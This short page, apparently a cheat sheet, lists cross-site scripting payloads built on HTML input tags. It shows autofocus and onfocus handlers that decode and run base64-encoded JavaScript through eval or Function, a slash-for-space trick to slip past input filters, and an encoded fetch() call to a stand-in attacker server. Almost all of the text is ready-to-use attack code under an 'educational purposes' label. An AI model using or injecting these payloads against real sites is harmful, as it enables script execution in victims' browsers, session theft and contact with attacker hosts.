<h1>Miscellaneous XSS Payloads - FOR EDUCATIONAL PURPOSES ONLY</h1>

<h2>Input Tags</h2>


```<input autofocus onfocus="eval(atob(this.id))" id="BASE64-ENCODED-JAVASCRIPT">```

```<input autofocus onfocus="Function(atob(this.id))()" id="BASE64-ENCODED-JAVASCRIPT">```


[REPLACE SPACES WITH /]

Replacing spaces with / in HTML might work because most browser's have error recovery. These payloads work in Mozilla, but it depends on how the browser handles error recovery. I only replace spaces with / to avoid
having to use spaces.

```<input/autofocus/onfocus="eval(atob(this.id))"/id="BASE64-ENCODED-JAVASCRIPT">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="BASE64-ENCODED-JAVASCRIPT">```

[EXAMPLE]

<b>fetch('http://myfakeattackerserver-do-not-interact-with-this-website.com')</b>

```<input/autofocus/onfocus="eval(atob(this.id))"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```

```<input/autofocus/onfocus="Function(atob(this.id))()"/id="ZmV0Y2goJ2h0dHA6Ly9teWZha2VhdHRhY2tlcnNlcnZlci1kby1ub3QtaW50ZXJhY3Qtd2l0aC10aGlzLXdlYnNpdGUuY29tJyk">```
